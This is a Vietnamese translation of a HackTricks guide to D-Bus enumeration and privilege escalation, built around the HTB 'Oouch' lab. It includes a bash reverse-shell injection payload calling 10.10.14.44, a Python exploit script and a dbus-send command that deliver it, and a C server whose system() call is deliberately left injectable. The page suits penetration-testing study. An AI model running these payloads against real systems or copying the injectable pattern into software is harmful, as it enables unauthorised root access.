# <span class="translation-source-anchor" id="d-bus-enumeration--command-injection-privilege-escalation"></span>Liệt kê D-Bus & leo thang đặc quyền thông qua chèn lệnh

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="gui-enumeration"></span>**Liệt kê bằng giao diện đồ họa**

D-Bus được sử dụng làm trung gian giao tiếp liên tiến trình (IPC) trong các môi trường máy tính để bàn Ubuntu. Trên Ubuntu, có thể thấy nhiều bus thông điệp hoạt động đồng thời: bus hệ thống, chủ yếu được **các dịch vụ có đặc quyền sử dụng để cung cấp những dịch vụ liên quan trên toàn hệ thống**, và một bus phiên cho mỗi người dùng đã đăng nhập, cung cấp những dịch vụ chỉ liên quan đến người dùng cụ thể đó. Ở đây, trọng tâm chủ yếu là bus hệ thống vì nó gắn với các dịch vụ chạy ở mức đặc quyền cao hơn (ví dụ: root), do mục tiêu của chúng ta là nâng cao đặc quyền. Cần lưu ý rằng kiến trúc D-Bus sử dụng một 'bộ định tuyến' cho mỗi bus phiên, chịu trách nhiệm chuyển hướng thông điệp của máy khách đến các dịch vụ thích hợp dựa trên địa chỉ mà máy khách chỉ định cho dịch vụ họ muốn giao tiếp.<sup>[[1]](#references)</sup>

Các dịch vụ trên D-Bus được xác định bằng **đối tượng** và **giao diện** mà chúng cung cấp. Có thể hình dung các đối tượng như những thực thể lớp trong các ngôn ngữ OOP thông thường; mỗi thực thể được nhận diện duy nhất bằng một **đường dẫn đối tượng**. Đường dẫn này, tương tự đường dẫn hệ thống tệp, nhận diện duy nhất từng đối tượng mà dịch vụ cung cấp. Một giao diện quan trọng cho mục đích nghiên cứu là giao diện **org.freedesktop.DBus.Introspectable** , có một phương thức duy nhất là Introspect. Phương thức này trả về biểu diễn XML của các phương thức, tín hiệu và thuộc tính được đối tượng hỗ trợ; ở đây tập trung vào các phương thức, bỏ qua thuộc tính và tín hiệu.

Để giao tiếp với giao diện D-Bus, chúng tôi sử dụng hai công cụ: một công cụ CLI tên là **gdbus** để dễ dàng gọi các phương thức mà D-Bus cung cấp trong tập lệnh, và [**D-Feet**](https://wiki.gnome.org/Apps/DFeet), một công cụ GUI viết bằng Python, được thiết kế để liệt kê các dịch vụ có trên mỗi bus và hiển thị các đối tượng nằm trong từng dịch vụ.

```bash
sudo apt-get install d-feet
```

Nếu bạn đang kiểm tra **bus phiên**, trước tiên hãy xác nhận địa chỉ hiện tại:

```bash
echo "$DBUS_SESSION_BUS_ADDRESS"
```

![https://unit42.paloaltonetworks.com/wp-content/uploads/2019/07/word-image-21.png](https://unit42.paloaltonetworks.com/wp-content/uploads/2019/07/word-image-21.png)

![https://unit42.paloaltonetworks.com/wp-content/uploads/2019/07/word-image-22.png](https://unit42.paloaltonetworks.com/wp-content/uploads/2019/07/word-image-22.png)

Ảnh đầu tiên cho thấy các dịch vụ được đăng ký trên bus hệ thống D-Bus; **org.debin.apt** được làm nổi bật sau khi chọn nút System Bus. D-Feet truy vấn dịch vụ này để lấy các đối tượng, rồi hiển thị giao diện, phương thức, thuộc tính và tín hiệu của những đối tượng được chọn như thấy trong ảnh thứ hai. Chữ ký của từng phương thức cũng được trình bày chi tiết.

Một tính năng đáng chú ý là hiển thị **ID tiến trình (pid)** và **dòng lệnh** của dịch vụ, hữu ích để xác nhận dịch vụ có chạy với đặc quyền nâng cao hay không, điều quan trọng đối với mức độ phù hợp của nghiên cứu.

**D-Feet cũng cho phép gọi phương thức**: người dùng có thể nhập biểu thức Python làm tham số; D-Feet chuyển đổi chúng sang kiểu D-Bus trước khi gửi đến dịch vụ.

Tuy nhiên, lưu ý rằng **một số phương thức yêu cầu xác thực** trước khi cho phép chúng ta gọi. Chúng ta sẽ bỏ qua các phương thức này, vì ngay từ đầu mục tiêu của chúng ta là nâng cao đặc quyền mà không cần thông tin xác thực.

Cũng cần lưu ý rằng một số dịch vụ truy vấn một dịch vụ D-Bus khác có tên org.freedeskto.PolicyKit1 để xác định người dùng có được phép thực hiện một số hành động nhất định hay không.

## <span class="translation-source-anchor" id="cmd-line-enumeration"></span>**Liệt kê bằng dòng lệnh**

### <span class="translation-source-anchor" id="list-service-objects"></span>Liệt kê đối tượng dịch vụ

Có thể liệt kê các giao diện D-Bus đã mở bằng:

```bash
busctl list #List D-Bus interfaces

NAME                                   PID PROCESS         USER             CONNECTION    UNIT                      SE
:1.0                                     1 systemd         root             :1.0          init.scope                -
:1.1345                              12817 busctl          qtc              :1.1345       session-729.scope         72
:1.2                                  1576 systemd-timesyn systemd-timesync :1.2          systemd-timesyncd.service -
:1.3                                  2609 dbus-server     root             :1.3          dbus-server.service       -
:1.4                                  2606 wpa_supplicant  root             :1.4          wpa_supplicant.service    -
:1.6                                  2612 systemd-logind  root             :1.6          systemd-logind.service    -
:1.8                                  3087 unattended-upgr root             :1.8          unattended-upgrades.serv… -
:1.820                                6583 systemd         qtc              :1.820        user@1000.service         -
com.ubuntu.SoftwareProperties            - -               -                (activatable) -                         -
fi.epitest.hostap.WPASupplicant       2606 wpa_supplicant  root             :1.4          wpa_supplicant.service    -
fi.w1.wpa_supplicant1                 2606 wpa_supplicant  root             :1.4          wpa_supplicant.service    -
htb.oouch.Block                       2609 dbus-server     root             :1.3          dbus-server.service       -
org.bluez                                - -               -                (activatable) -                         -
org.freedesktop.DBus                     1 systemd         root             -             init.scope                -
org.freedesktop.PackageKit               - -               -                (activatable) -                         -
org.freedesktop.PolicyKit1               - -               -                (activatable) -                         -
org.freedesktop.hostname1                - -               -                (activatable) -                         -
org.freedesktop.locale1                  - -               -                (activatable) -                         -
```

Các dịch vụ được đánh dấu là **`(activatable)`** đặc biệt đáng chú ý vì chúng **chưa chạy**, nhưng một yêu cầu qua bus có thể khởi chạy chúng theo yêu cầu. Đừng chỉ dừng lại ở `busctl list`; hãy ánh xạ các tên đó sang những tệp nhị phân thực tế mà chúng sẽ thực thi.

```bash
ls -la /usr/share/dbus-1/system-services/ /usr/share/dbus-1/services/ 2>/dev/null
grep -RInE '^(Name|Exec|User)=' /usr/share/dbus-1/system-services /usr/share/dbus-1/services 2>/dev/null
```

Việc này nhanh chóng cho bạn biết đường dẫn `Exec=` nào sẽ khởi chạy khi có tên dịch vụ có thể kích hoạt, và dịch vụ chạy dưới danh tính nào. Nếu tệp nhị phân hoặc chuỗi thực thi của nó được bảo vệ kém, một dịch vụ chưa hoạt động vẫn có thể trở thành con đường leo thang đặc quyền.

Đối với một dịch vụ tạo ảnh USB có đặc quyền, hãy đối chiếu tên trên system bus với chính sách **có hiệu lực** cho hành động ghi ảnh của dịch vụ. Một quy tắc cũ của nhà cung cấp có thể cấp cho một nhóm Unix quản trị `ResultActive=yes` mà không yêu cầu nhập mật khẩu; hãy xác nhận tài khoản hiện tại thuộc nhóm đó, phiên đang hoạt động, quy tắc thực sự được tải và không bị ghi đè, và trình trợ giúp đã cài đặt vẫn chấp nhận đường dẫn nguồn và đích do người gọi lựa chọn. Chỉ riêng mô tả dịch vụ hoặc phiên bản gói cũ không chứng minh được khả năng truy cập tệp tùy ý. Việc thiếu mô tả kích hoạt cũng không loại trừ khả năng dịch vụ đã chạy sẵn. Kiểm tra các tệp chính sách và dịch vụ cố định mà không gọi phương thức ghi ảnh; xem [bài phân tích dịch vụ gốc](https://unit42.paloaltonetworks.com/usbcreator-d-bus-privilege-escalation-in-ubuntu-desktop/).

#### <span class="translation-source-anchor" id="connections"></span>Kết nối

[Từ Wikipedia:](https://en.wikipedia.org/wiki/D-Bus) Khi một tiến trình thiết lập kết nối với một bus, bus sẽ gán cho kết nối một tên bus đặc biệt gọi là _tên kết nối duy nhất_. Tên bus thuộc loại này là bất biến—được đảm bảo không thay đổi chừng nào kết nối còn tồn tại—và quan trọng hơn, không thể được sử dụng lại trong suốt vòng đời của bus. Điều này có nghĩa là không có kết nối nào khác với bus đó từng được gán tên kết nối duy nhất như vậy, ngay cả khi cùng một tiến trình đóng kết nối với bus rồi tạo một kết nối mới. Tên kết nối duy nhất dễ nhận biết vì chúng bắt đầu bằng ký tự hai chấm—vốn bị cấm trong các trường hợp khác.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="service-object-info"></span>Thông tin đối tượng dịch vụ

Sau đó, bạn có thể lấy một số thông tin về giao diện bằng cách dùng:

```bash
busctl status htb.oouch.Block #Get info of "htb.oouch.Block" interface

PID=2609
PPID=1
TTY=n/a
UID=0
EUID=0
SUID=0
FSUID=0
GID=0
EGID=0
SGID=0
FSGID=0
SupplementaryGIDs=
Comm=dbus-server
CommandLine=/root/dbus-server
Label=unconfined
CGroup=/system.slice/dbus-server.service
Unit=dbus-server.service
Slice=system.slice
UserUnit=n/a
UserSlice=n/a
Session=n/a
AuditLoginUID=n/a
AuditSessionID=n/a
UniqueName=:1.3
EffectiveCapabilities=cap_chown cap_dac_override cap_dac_read_search
        cap_fowner cap_fsetid cap_kill cap_setgid
        cap_setuid cap_setpcap cap_linux_immutable cap_net_bind_service
        cap_net_broadcast cap_net_admin cap_net_raw cap_ipc_lock
        cap_ipc_owner cap_sys_module cap_sys_rawio cap_sys_chroot
        cap_sys_ptrace cap_sys_pacct cap_sys_admin cap_sys_boot
        cap_sys_nice cap_sys_resource cap_sys_time cap_sys_tty_config
        cap_mknod cap_lease cap_audit_write cap_audit_control
        cap_setfcap cap_mac_override cap_mac_admin cap_syslog
        cap_wake_alarm cap_block_suspend cap_audit_read
PermittedCapabilities=cap_chown cap_dac_override cap_dac_read_search
        cap_fowner cap_fsetid cap_kill cap_setgid
        cap_setuid cap_setpcap cap_linux_immutable cap_net_bind_service
        cap_net_broadcast cap_net_admin cap_net_raw cap_ipc_lock
        cap_ipc_owner cap_sys_module cap_sys_rawio cap_sys_chroot
        cap_sys_ptrace cap_sys_pacct cap_sys_admin cap_sys_boot
        cap_sys_nice cap_sys_resource cap_sys_time cap_sys_tty_config
        cap_mknod cap_lease cap_audit_write cap_audit_control
        cap_setfcap cap_mac_override cap_mac_admin cap_syslog
        cap_wake_alarm cap_block_suspend cap_audit_read
InheritableCapabilities=
BoundingCapabilities=cap_chown cap_dac_override cap_dac_read_search
        cap_fowner cap_fsetid cap_kill cap_setgid
        cap_setuid cap_setpcap cap_linux_immutable cap_net_bind_service
        cap_net_broadcast cap_net_admin cap_net_raw cap_ipc_lock
        cap_ipc_owner cap_sys_module cap_sys_rawio cap_sys_chroot
        cap_sys_ptrace cap_sys_pacct cap_sys_admin cap_sys_boot
        cap_sys_nice cap_sys_resource cap_sys_time cap_sys_tty_config
        cap_mknod cap_lease cap_audit_write cap_audit_control
        cap_setfcap cap_mac_override cap_mac_admin cap_syslog
        cap_wake_alarm cap_block_suspend cap_audit_read
```

Ngoài ra, hãy đối chiếu tên bus với đơn vị `systemd` và đường dẫn tệp thực thi tương ứng:

```bash
systemctl status dbus-server.service --no-pager
systemctl cat dbus-server.service
namei -l /root/dbus-server
```

Điều này trả lời câu hỏi vận hành quan trọng khi leo thang đặc quyền: **nếu lời gọi phương thức thành công, tệp nhị phân thực tế và đơn vị nào sẽ thực hiện hành động?**

### <span class="translation-source-anchor" id="list-interfaces-of-a-service-object"></span>Liệt kê các giao diện của đối tượng dịch vụ

Bạn cần có đủ quyền.

```bash
busctl tree htb.oouch.Block #Get Interfaces of the service object

└─/htb
  └─/htb/oouch
    └─/htb/oouch/Block
```

### <span class="translation-source-anchor" id="introspect-interface-of-a-service-object"></span>Kiểm tra nội quan giao diện của đối tượng dịch vụ

Lưu ý rằng trong ví dụ này, giao diện mới nhất được phát hiện bằng tham số `tree` đã được chọn (_xem phần trước_):

```bash
busctl introspect htb.oouch.Block /htb/oouch/Block #Get methods of the interface

NAME                                TYPE      SIGNATURE RESULT/VALUE FLAGS
htb.oouch.Block                     interface -         -            -
.Block                              method    s         s            -
org.freedesktop.DBus.Introspectable interface -         -            -
.Introspect                         method    -         s            -
org.freedesktop.DBus.Peer           interface -         -            -
.GetMachineId                       method    -         s            -
.Ping                               method    -         -            -
org.freedesktop.DBus.Properties     interface -         -            -
.Get                                method    ss        v            -
.GetAll                             method    s         a{sv}        -
.Set                                method    ssv       -            -
.PropertiesChanged                  signal    sa{sv}as  -            -
```

Lưu ý phương thức `.Block` của giao diện `htb.oouch.Block` (giao diện mà chúng ta quan tâm). Chữ "s" ở các cột khác có thể có nghĩa là phương thức đang chờ một chuỗi.

Trước khi thử bất kỳ thao tác nguy hiểm nào, hãy kiểm tra trước một phương thức **thiên về đọc** hoặc có rủi ro thấp. Cách này giúp phân biệt rõ ba trường hợp: sai cú pháp, có thể truy cập nhưng bị từ chối, hoặc có thể truy cập và được cho phép.

```bash
busctl call org.freedesktop.login1 /org/freedesktop/login1 org.freedesktop.login1.Manager CanReboot
gdbus call --system --dest org.freedesktop.login1 --object-path /org/freedesktop/login1 --method org.freedesktop.login1.Manager.CanReboot
```

### <span class="translation-source-anchor" id="correlate-d-bus-methods-with-policies-and-actions"></span>Đối chiếu các phương thức D-Bus với chính sách và hành động

Tính năng introspection cho bạn biết **những gì** bạn có thể gọi, nhưng không cho biết **vì sao** một lệnh gọi được cho phép hoặc bị từ chối. Để đánh giá nhanh khả năng leo thang đặc quyền thực tế, bạn thường cần kiểm tra **đồng thời ba lớp**:

1. **Siêu dữ liệu kích hoạt** (tệp `.service` hoặc `SystemdService=`) để xác định tệp nhị phân và unit nào sẽ thực sự chạy.
2. **Chính sách XML của D-Bus** (`/etc/dbus-1/system.d/`, `/usr/share/dbus-1/system.d/`) để xác định ai được phép `own`, `send_destination` hoặc `receive_sender`.
3. **Tệp hành động Polkit** (`/usr/share/polkit-1/actions/*.policy`) để tìm hiểu mô hình ủy quyền mặc định (`allow_active`, `allow_inactive`, `auth_admin`, `auth_self`, `org.freedesktop.policykit.imply`).

Các lệnh hữu ích:

```bash
grep -RInE '^(Name|Exec|SystemdService|User)=' /usr/share/dbus-1/system-services /usr/share/dbus-1/services 2>/dev/null
grep -RInE '<(allow|deny) (own|send_destination|receive_sender)=|user=|group=' /etc/dbus-1/system.d /usr/share/dbus-1/system.d /etc/dbus-1/system-local.d 2>/dev/null
grep -RInE 'allow_active|allow_inactive|auth_admin|auth_self|org\.freedesktop\.policykit\.imply' /usr/share/polkit-1/actions 2>/dev/null
pkaction --verbose
```

**Đừng** giả định rằng mỗi phương thức D-Bus tương ứng chính xác với một hành động Polkit. Cùng một phương thức có thể chọn hành động khác nhau tùy vào đối tượng được sửa đổi hoặc ngữ cảnh lúc chạy. Vì vậy, quy trình thực tế là:

1. `busctl introspect` / `gdbus introspect`
2. `pkaction --verbose` và grep các tệp `.policy` liên quan
3. thăm dò trực tiếp với rủi ro thấp bằng `busctl call`, `gdbus call` hoặc `dbusmap --enable-probes --null-agent`

Các dịch vụ proxy hoặc tương thích cần được chú ý hơn. Một **proxy chạy bằng root** chuyển tiếp yêu cầu đến một dịch vụ D-Bus khác qua kết nối riêng đã được thiết lập trước có thể vô tình khiến dịch vụ backend xem mọi yêu cầu đều đến từ UID 0, trừ khi danh tính của bên gọi ban đầu được xác thực lại.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="monitorcapture-interface"></span>Giao diện giám sát/ghi lại

Khi có đủ quyền (chỉ có quyền `send_destination` và `receive_sender` thì chưa đủ), bạn có thể **giám sát một giao tiếp D-Bus**.

Để **giám sát** một **giao tiếp** , bạn cần là **root.** Nếu vẫn gặp vấn đề dù đã là root, hãy xem [https://piware.de/2013/09/how-to-watch-system-d-bus-method-calls/](https://piware.de/2013/09/how-to-watch-system-d-bus-method-calls/) và [https://wiki.ubuntu.com/DebuggingDBus](https://wiki.ubuntu.com/DebuggingDBus)

> [!WARNING]
> Nếu bạn biết cách cấu hình tệp cấu hình D-Bus để **cho phép người dùng không phải root nghe lén** giao tiếp, vui lòng **liên hệ với tôi**!

Các cách giám sát khác nhau:

```bash
sudo busctl monitor htb.oouch.Block #Monitor only specified
sudo busctl monitor #System level, even if this works you will only see messages you have permissions to see
sudo dbus-monitor --system #System level, even if this works you will only see messages you have permissions to see
```

Trong ví dụ sau, giao diện `htb.oouch.Block` được giám sát và **thông điệp "**_**lalalalal**_**" được gửi qua giao tiếp nhầm lẫn**:

```bash
busctl monitor htb.oouch.Block

Monitoring bus message stream.
‣ Type=method_call  Endian=l  Flags=0  Version=1  Priority=0 Cookie=2
  Sender=:1.1376  Destination=htb.oouch.Block  Path=/htb/oouch/Block  Interface=htb.oouch.Block  Member=Block
  UniqueName=:1.1376
  MESSAGE "s" {
          STRING "lalalalal";
  };

‣ Type=method_return  Endian=l  Flags=1  Version=1  Priority=0 Cookie=16  ReplyCookie=2
  Sender=:1.3  Destination=:1.1376
  UniqueName=:1.3
  MESSAGE "s" {
          STRING "Carried out :D";
  };
```

Bạn có thể dùng `capture` thay cho `monitor` để lưu kết quả vào tệp **pcapng** mà Wireshark có thể mở:

```bash
sudo busctl capture htb.oouch.Block > dbus-htb.oouch.Block.pcapng
sudo busctl capture > system-bus.pcapng
```

#### <span class="translation-source-anchor" id="filtering-all-the-noise"></span>Lọc bỏ mọi nhiễu <a href="#filtering_all_the_noise" id="filtering_all_the_noise"></a>

Nếu bus có quá nhiều thông tin, hãy truyền vào quy tắc khớp như sau:

```bash
dbus-monitor "type=signal,sender='org.gnome.TypingMonitor',interface='org.gnome.TypingMonitor'"
```

Có thể chỉ định nhiều quy tắc. Nếu một thông điệp khớp với _bất kỳ_ quy tắc nào, thông điệp đó sẽ được in ra. Ví dụ:

```bash
dbus-monitor "type=error" "sender=org.freedesktop.SystemToolsBackends"
```

```bash
dbus-monitor "type=method_call" "type=method_return" "type=error"
```

Xem [tài liệu D-Bus](http://dbus.freedesktop.org/doc/dbus-specification.html) để biết thêm thông tin về cú pháp quy tắc khớp.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="more"></span>Thêm

`busctl` còn có nhiều tùy chọn hơn nữa, [**xem tất cả tại đây**](https://www.freedesktop.org/software/systemd/man/busctl.html).

## <span class="translation-source-anchor" id="vulnerable-scenario"></span>**Kịch bản dễ bị tấn công**

Với tư cách người dùng **qtc bên trong máy chủ "oouch" của HTB** , bạn có thể tìm thấy một **tệp cấu hình D-Bus bất thường** nằm tại _/etc/dbus-1/system.d/htb.oouch.Block.conf_:

```xml
<?xml version="1.0" encoding="UTF-8"?> <!-- -*- XML -*- -->

<!DOCTYPE busconfig PUBLIC
 "-//freedesktop//DTD D-BUS Bus Configuration 1.0//EN"
 "http://www.freedesktop.org/standards/dbus/1.0/busconfig.dtd">

<busconfig>

    <policy user="root">
        <allow own="htb.oouch.Block"/>
    </policy>

	<policy user="www-data">
		<allow send_destination="htb.oouch.Block"/>
		<allow receive_sender="htb.oouch.Block"/>
	</policy>

</busconfig>
```

Từ cấu hình trước, lưu ý rằng **bạn cần là người dùng `root` hoặc `www-data` để gửi và nhận thông tin** qua giao tiếp D-BUS này.

Với tư cách người dùng **qtc** bên trong vùng chứa Docker **aeb4525789d8** , bạn có thể tìm thấy một số mã liên quan đến dbus trong tệp _/code/oouch/routes.py._ Đây là đoạn mã đáng chú ý:

```python
if primitive_xss.search(form.textfield.data):
        bus = dbus.SystemBus()
        block_object = bus.get_object('htb.oouch.Block', '/htb/oouch/Block')
        block_iface = dbus.Interface(block_object, dbus_interface='htb.oouch.Block')

        client_ip = request.environ.get('REMOTE_ADDR', request.remote_addr)
        response = block_iface.Block(client_ip)
        bus.close()
        return render_template('hacker.html', title='Hacker')
```

Như bạn thấy, mã đang **kết nối với một giao diện D-Bus** và gửi "client_ip" tới **hàm "Block"** .

Ở phía bên kia của kết nối D-Bus, có một tệp nhị phân được biên dịch từ C đang chạy. Đoạn mã này **lắng nghe** trên kết nối D-Bus **để nhận địa chỉ IP và gọi iptables thông qua hàm `system`** để chặn địa chỉ IP được chỉ định.\
**Lời gọi `system` được cố ý để dễ bị tấn công chèn lệnh**, do đó payload như sau sẽ tạo một reverse shell: `;bash -c 'bash -i >& /dev/tcp/10.10.14.44/9191 0>&1' #`

### <span class="translation-source-anchor" id="exploit-it"></span>Khai thác nó

Ở cuối trang này, bạn có thể tìm thấy **toàn bộ mã C của ứng dụng D-Bus**. Trong đó, ở các dòng 91–97, bạn có thể tìm thấy **cách `D-Bus object path`** **và `interface name`** được **đăng ký**. Thông tin này sẽ cần thiết để gửi thông tin đến kết nối D-Bus:

```c
        /* Install the object */
        r = sd_bus_add_object_vtable(bus,
                                     &slot,
                                     "/htb/oouch/Block",  /* interface */
                                     "htb.oouch.Block",   /* service object */
                                     block_vtable,
                                     NULL);
```

Ngoài ra, ở dòng 57, bạn có thể thấy **phương thức duy nhất được đăng ký** cho giao tiếp D-Bus này có tên là `Block`(_**Đó là lý do trong phần sau, payload sẽ được gửi đến đối tượng dịch vụ `htb.oouch.Block`, giao diện `/htb/oouch/Block` và phương thức có tên `Block`**_):

```c
SD_BUS_METHOD("Block", "s", "s", method_block, SD_BUS_VTABLE_UNPRIVILEGED),
```

#### Python

Đoạn mã Python sau sẽ gửi payload đến kết nối D-Bus, tới phương thức `Block` thông qua `block_iface.Block(runme)` (_lưu ý rằng đoạn mã này được trích từ phần mã trước đó_):

```python
import dbus
bus = dbus.SystemBus()
block_object = bus.get_object('htb.oouch.Block', '/htb/oouch/Block')
block_iface = dbus.Interface(block_object, dbus_interface='htb.oouch.Block')
runme = ";bash -c 'bash -i >& /dev/tcp/10.10.14.44/9191 0>&1' #"
response = block_iface.Block(runme)
bus.close()
```

#### <span class="translation-source-anchor" id="busctl-and-dbus-send"></span>busctl và dbus-send

```bash
dbus-send --system --print-reply --dest=htb.oouch.Block /htb/oouch/Block htb.oouch.Block.Block string:';pring -c 1 10.10.14.44 #'
```

- `dbus-send` là một công cụ dùng để gửi thông điệp đến “Message Bus”
- Message Bus – Phần mềm được các hệ thống sử dụng để giúp các ứng dụng giao tiếp với nhau. Nó có liên quan đến Message Queue (các thông điệp được sắp xếp theo thứ tự), nhưng trong Message Bus, các thông điệp được gửi theo mô hình đăng ký và cũng rất nhanh.
- Thẻ “-system” được dùng để cho biết đây là thông điệp hệ thống, không phải thông điệp phiên (theo mặc định).
- Thẻ “–print-reply” được dùng để in thông điệp của chúng ta đúng cách và nhận mọi phản hồi ở định dạng con người có thể đọc được.
- “–dest=Dbus-Interface-Block” là địa chỉ của giao diện Dbus.
- “–string:” – Loại thông điệp mà chúng ta muốn gửi đến giao diện. Có nhiều định dạng gửi thông điệp như double, bytes, boolean, int, objpath. Trong số này, “đường dẫn đối tượng” rất hữu ích khi chúng ta muốn gửi đường dẫn của một tệp đến giao diện Dbus. Trong trường hợp này, chúng ta có thể dùng một tệp đặc biệt (FIFO) để truyền lệnh đến giao diện thông qua tên tệp. “string:;” – Cách này gọi lại đường dẫn đối tượng, tại đó chúng ta đặt tệp/lệnh reverse shell FIFO.

_Lưu ý rằng trong `htb.oouch.Block.Block`, phần đầu tiên (`htb.oouch.Block`) tham chiếu đến đối tượng dịch vụ, còn phần cuối (`.Block`) tham chiếu đến tên phương thức._

### <span class="translation-source-anchor" id="c-code"></span>Mã C

```c:d-bus_server.c
//sudo apt install pkgconf
//sudo apt install libsystemd-dev
//gcc d-bus_server.c -o dbus_server `pkg-config --cflags --libs libsystemd`

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <errno.h>
#include <unistd.h>
#include <systemd/sd-bus.h>

static int method_block(sd_bus_message *m, void *userdata, sd_bus_error *ret_error) {
        char* host = NULL;
        int r;

        /* Read the parameters */
        r = sd_bus_message_read(m, "s", &host);
        if (r < 0) {
                fprintf(stderr, "Failed to obtain hostname: %s\n", strerror(-r));
                return r;
        }

        char command[] = "iptables -A PREROUTING -s %s -t mangle -j DROP";

        int command_len = strlen(command);
        int host_len = strlen(host);

        char* command_buffer = (char *)malloc((host_len + command_len) * sizeof(char));
        if(command_buffer == NULL) {
                fprintf(stderr, "Failed to allocate memory\n");
                return -1;
        }

        sprintf(command_buffer, command, host);

        /* In the first implementation, we simply ran command using system(), since the expected DBus
         * to be threading automatically. However, DBus does not thread and the application will hang
         * forever if some user spawns a shell. Thefore we need to fork (easier than implementing real
         * multithreading)
         */
        int pid = fork();

        if ( pid == 0 ) {
            /* Here we are in the child process. We execute the command and eventually exit. */
            system(command_buffer);
            exit(0);
        } else {
            /* Here we are in the parent process or an error occured. We simply send a genric message.
             * In the first implementation we returned separate error messages for success or failure.
             * However, now we cannot wait for results of the system call. Therefore we simply return
             * a generic. */
            return sd_bus_reply_method_return(m, "s", "Carried out :D");
        }
        r = system(command_buffer);
}


/* The vtable of our little object, implements the net.poettering.Calculator interface */
static const sd_bus_vtable block_vtable[] = {
        SD_BUS_VTABLE_START(0),
        SD_BUS_METHOD("Block", "s", "s", method_block, SD_BUS_VTABLE_UNPRIVILEGED),
        SD_BUS_VTABLE_END
};


int main(int argc, char *argv[]) {
        /*
         * Main method, registeres the htb.oouch.Block service on the system dbus.
         *
         * Paramaters:
         *      argc            (int)             Number of arguments, not required
         *      argv[]          (char**)          Argument array, not required
         *
         * Returns:
         *      Either EXIT_SUCCESS ot EXIT_FAILURE. Howeverm ideally it stays alive
         *      as long as the user keeps it alive.
         */


        /* To prevent a huge numer of defunc process inside the tasklist, we simply ignore client signals */
        signal(SIGCHLD,SIG_IGN);

        sd_bus_slot *slot = NULL;
        sd_bus *bus = NULL;
        int r;

        /* First we need to connect to the system bus. */
        r = sd_bus_open_system(&bus);
        if (r < 0)
        {
                fprintf(stderr, "Failed to connect to system bus: %s\n", strerror(-r));
                goto finish;
        }

        /* Install the object */
        r = sd_bus_add_object_vtable(bus,
                                     &slot,
                                     "/htb/oouch/Block",  /* interface */
                                     "htb.oouch.Block",   /* service object */
                                     block_vtable,
                                     NULL);
        if (r < 0) {
                fprintf(stderr, "Failed to install htb.oouch.Block: %s\n", strerror(-r));
                goto finish;
        }

        /* Register the service name to find out object */
        r = sd_bus_request_name(bus, "htb.oouch.Block", 0);
        if (r < 0) {
                fprintf(stderr, "Failed to acquire service name: %s\n", strerror(-r));
                goto finish;
        }

        /* Infinite loop to process the client requests */
        for (;;) {
                /* Process requests */
                r = sd_bus_process(bus, NULL);
                if (r < 0) {
                        fprintf(stderr, "Failed to process bus: %s\n", strerror(-r));
                        goto finish;
                }
                if (r > 0) /* we processed a request, try to process another one, right-away */
                        continue;

                /* Wait for the next request to process */
                r = sd_bus_wait(bus, (uint64_t) -1);
                if (r < 0) {
                        fprintf(stderr, "Failed to wait on bus: %s\n", strerror(-r));
                        goto finish;
                }
        }

finish:
        sd_bus_slot_unref(slot);
        sd_bus_unref(bus);

        return r < 0 ? EXIT_FAILURE : EXIT_SUCCESS;
}
```

## <span class="translation-source-anchor" id="automated-enumeration-helpers-2023-2025"></span>Các công cụ hỗ trợ liệt kê tự động (2023–2025)

Việc liệt kê thủ công một bề mặt tấn công D-Bus lớn bằng `busctl`/`gdbus` nhanh chóng trở nên rất mất công. Hai tiện ích FOSS nhỏ được phát hành trong vài năm gần đây có thể giúp đẩy nhanh quá trình này trong các chiến dịch red team hoặc CTF:

### <span class="translation-source-anchor" id="dbusmap-nmap-for-d-bus"></span>dbusmap (“Nmap cho D-Bus”)
* Tác giả: @taviso – [https://github.com/taviso/dbusmap](https://github.com/taviso/dbusmap)<sup>[[5]](#references)</sup>
* Viết bằng C; một tệp nhị phân tĩnh duy nhất (<50 kB) quét mọi đường dẫn đối tượng, lấy XML `Introspect` và ánh xạ đường dẫn đó với PID/UID sở hữu.<sup>[[5]](#references)</sup>
* Các cờ hữu ích:
  ```bash
  # List every service on the *system* bus and dump all callable methods
  sudo dbus-map --dump-methods

  # Actively probe methods/properties you can reach without Polkit prompts
  sudo dbus-map --enable-probes --null-agent --dump-methods --dump-properties
  ```
* Công cụ đánh dấu các tên định danh sẵn có không được bảo vệ bằng `!`, giúp nhanh chóng phát hiện các dịch vụ bạn có thể *chiếm quyền sở hữu* hoặc các lệnh gọi phương thức có thể truy cập từ shell không có đặc quyền.

### uptux.py
* Tác giả: @initstring – [https://github.com/initstring/uptux](https://github.com/initstring/uptux)<sup>[[6]](#references)</sup>
* Tập lệnh chỉ dùng Python, tìm các đường dẫn *có thể ghi* trong các unit systemd **và** các tệp chính sách D-Bus có quyền quá rộng (ví dụ: `send_destination="*"`).<sup>[[6]](#references)</sup>
* Cách dùng nhanh:
  ```bash
  python3 uptux.py -n          # run all checks but don’t write a log file
  python3 uptux.py -d          # enable verbose debug output
  ```
* Mô-đun D-Bus tìm kiếm các thư mục bên dưới và làm nổi bật mọi dịch vụ có thể bị giả mạo hoặc chiếm quyền bởi người dùng thông thường:
  * `/etc/dbus-1/system.d/` và `/usr/share/dbus-1/system.d/`
  * `/etc/dbus-1/system-local.d/` (ghi đè của nhà cung cấp)

---

## <span class="translation-source-anchor" id="notable-d-bus-privilege-escalation-bugs-2024-2025"></span>Các lỗi leo thang đặc quyền D-Bus đáng chú ý (2024–2025)

Theo dõi các CVE mới được công bố sẽ giúp phát hiện những mẫu không an toàn tương tự trong mã tùy chỉnh. Hai ví dụ gần đây tiêu biểu là:<sup>[[2]](#references)[[3]](#references)</sup>

| Năm | CVE | Thành phần | Nguyên nhân gốc rễ | Bài học tấn công |
|------|-----|-----------|------------|------------------|
| 2024 | CVE-2024-45752 | `logiops` ≤ 0.3.4 (`logid`) | Dịch vụ chạy với quyền root để lộ một giao diện D-Bus mà người dùng không có đặc quyền có thể cấu hình lại, bao gồm cả việc tải hành vi macro do kẻ tấn công kiểm soát. | Nếu một daemon để lộ chức năng **quản lý thiết bị/cấu hình/hồ sơ** trên bus hệ thống, hãy xem cấu hình có thể ghi và các tính năng macro là phương tiện thực thi mã, chứ không chỉ là “cài đặt”. |
